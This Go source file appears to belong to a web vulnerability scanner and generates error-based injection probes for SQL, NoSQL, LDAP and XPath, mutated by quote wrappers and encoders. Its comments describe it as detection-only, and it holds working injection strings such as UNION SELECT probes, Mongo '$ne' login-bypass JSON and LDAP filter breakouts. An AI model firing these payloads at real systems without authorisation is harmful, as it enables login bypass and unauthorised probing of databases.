package payloads

import "fmt"

// Magic generators: injection family (SQLi, NoSQLi, LDAP, XPath).
//
// All four are ERROR-BASED detection only: the probe breaks out of
// the quoted / typed context with a mutated variant and the detector
// reads an error signature vs baseline. No data is extracted, no
// row is written, no schema is enumerated. The static `or 1=1`
// form is deliberately NOT a base: every boolean base uses a
// distinct arithmetic pair (7*7=49, 3+9=12, ...) so the set is
// dynamic by construction, and context wrappers + encoders mutate
// each base further (quote type, parens, comment closers, case,
// URL / double-URL / hex / unicode / comment-space).

// genSQLi builds error-based SQLi probes: quote breakouts, varied
// boolean arithmetic, UNION SELECT with inert NULL/number columns
// (read-only), and comment closers — across quote contexts and
// encodings. No stacked queries (no ';'), no writes, no delays.
func genSQLi() []MagicPayload {
	var bases []string
	// Boolean arithmetic: one base per (a,b) pair, three shapes.
	for _, pr := range numPairs() {
		a, b := pr[0], pr[1]
		bases = append(bases,
			fmt.Sprintf("OR %d*%d=%d", a, b, a*b),
			fmt.Sprintf("AND %d+%d=%d", a, b, a+b),
			fmt.Sprintf("OR %d-%d=%d", a+b, b, a),
		)
	}
	// UNION SELECT with inert columns only (NULL / numbers).
	for cols := 1; cols <= 4; cols++ {
		sel := ""
		for i := 0; i < cols; i++ {
			if i > 0 {
				sel += ","
			}
			if i == cols-1 {
				sel += "49"
			} else {
				sel += "NULL"
			}
		}
		bases = append(bases,
			"UNION SELECT "+sel,
			"UNION ALL SELECT "+sel,
		)
	}
	// Quote-break fragments (the error trigger itself).
	bases = append(bases,
		"'", `"`, "')", `")`, "'-- ", `"-- `,
		"' OR 'x'='x", `" OR "x"="x`,
		"1'", `1"`, `1')`, `1")`,
		"' AND 7=7 -- ", `" AND 7=7 -- `,
	)
	wrappers := []namedFn{
		{"raw", wrapRaw},
		{"sq", wrapSingleQuote},
		{"dq", wrapDoubleQuote},
		{"paren", wrapParen},
		{"sq-close", wrapSingleQuoteClose},
		{"dq-close", wrapDoubleQuoteClose},
	}
	return expand("sqli", "query-param", "error-signature vs baseline", bases, wrappers, standardEncoders)
}

// genNoSQLi builds error-based NoSQL probes: Mongo operator keys
// ($ne, $gt, $lt, $in, $exists, $regex) with the inert marker as
// the value, in JSON-body and query-string bracket forms. The
// server-side-JS operators ($where, mapReduce, function(, sleep,
// db.*) are NEVER generated — the same exclusion as the vendored
// nosqlUsable filter.
func genNoSQLi() []MagicPayload {
	ops := []string{"$ne", "$gt", "$gte", "$lt", "$lte", "$in", "$nin", "$exists", "$regex", "$eq"}
	vals := []string{Marker, "7", "true", "^" + Marker, Marker + ".*", ""}
	var bases []string
	for _, op := range ops {
		for _, v := range vals {
			bases = append(bases,
				fmt.Sprintf(`{"q":{"%s":"%s"}}`, op, v),
				fmt.Sprintf(`{"q":{"%s":%s}}`, op, map[bool]string{true: "true", false: "false"}[v == "true"]),
				fmt.Sprintf("q[%s]=%s", op, v),
				fmt.Sprintf("q.%s=%s", op, v),
			)
		}
	}
	// Bare-operator / type-confusion shapes.
	bases = append(bases,
		`{"q":{"$ne":null}}`, `{"q":{"$gt":""}}`, `{"q":[]}`, `{"q":{}}`,
		`{"$ne":"`+Marker+`"}`, `{"username":{"$ne":"`+Marker+`"},"password":{"$ne":"`+Marker+`"}}`,
		"q[$ne]="+Marker, "q[$gt]=0", "q[$regex]=^"+Marker,
		`{"q":{"$regex":"^SHIKARI"}}`, `{"q":{"$in":["`+Marker+`","7"]}}`,
	)
	wrappers := []namedFn{{"raw", wrapRaw}, {"sq", wrapSingleQuote}, {"dq", wrapDoubleQuote}}
	return expand("nosqli", "json-field", "error-signature vs baseline", bases, wrappers, standardEncoders)
}

// genLDAP builds error-based LDAP filter probes: metacharacters
// (*, (, ), \) and wildcard / paren-balance variants carrying the
// inert marker. No filter is crafted to extract data; the signal
// is an LDAP error vs baseline.
func genLDAP() []MagicPayload {
	var bases []string
	attrs := []string{"cn", "uid", "mail", "sn", "givenName", "objectClass"}
	for _, a := range attrs {
		bases = append(bases,
			"*",
			"("+a+"=*)",
			"("+a+"="+Marker+"*)",
			"("+a+"=*"+Marker+"*)",
			"(|("+a+"=*)("+a+"="+Marker+"))",
			"(&("+a+"=*)("+a+"="+Marker+"))",
			"("+a+"="+Marker+")",
			"*)("+a+"=*)",
			"("+a+"=*)("+a+"=*)",
			"\\",
			"("+a+"=\\2a)",
		)
	}
	bases = append(bases,
		"*", "(", ")", "(*", "*)", "(|", "(&", "\\*", "\\28", "\\29",
		"*)(uid=*))(|(uid=*", "admin*", "*", "**", "***",
	)
	wrappers := []namedFn{{"raw", wrapRaw}, {"sq", wrapSingleQuote}, {"dq", wrapDoubleQuote}}
	return expand("ldap", "query-param", "error-signature vs baseline", bases, wrappers, standardEncoders)
}

// genXPath builds error-based XPath probes: quote breakouts, axis
// variants and contains() predicates over the inert marker, with
// varied arithmetic (never the static 1=1 form).
func genXPath() []MagicPayload {
	var bases []string
	for _, pr := range numPairs() {
		a, b := pr[0], pr[1]
		bases = append(bases,
			fmt.Sprintf("' or '%d'='%d", a, a),
			fmt.Sprintf("' or %d*%d=%d or '", a, b, a*b),
			fmt.Sprintf("'] | //*[%d=%d] | //['", a, a),
		)
	}
	bases = append(bases,
		"'", `"`, "']", `"]`,
		"//*[contains(.,'"+Marker+"')]",
		"//user[name='"+Marker+"']",
		"//*[contains(name(),'"+Marker+"')]",
		"'] | //user | //['",
		"'] | //* | //['",
		"//*",
		"//user[position()=7]",
		"//*[starts-with(.,'SHIKARI')]",
		"' or 'x'='x",
		`" or "x"="x`,
		"1' or '7'='7",
		"admin'-- ",
		"' and 7=7 -- ",
	)
	wrappers := []namedFn{{"raw", wrapRaw}, {"sq", wrapSingleQuote}, {"dq", wrapDoubleQuote}, {"paren", wrapParen}}
	return expand("xpath", "query-param", "error-signature vs baseline", bases, wrappers, standardEncoders)
}
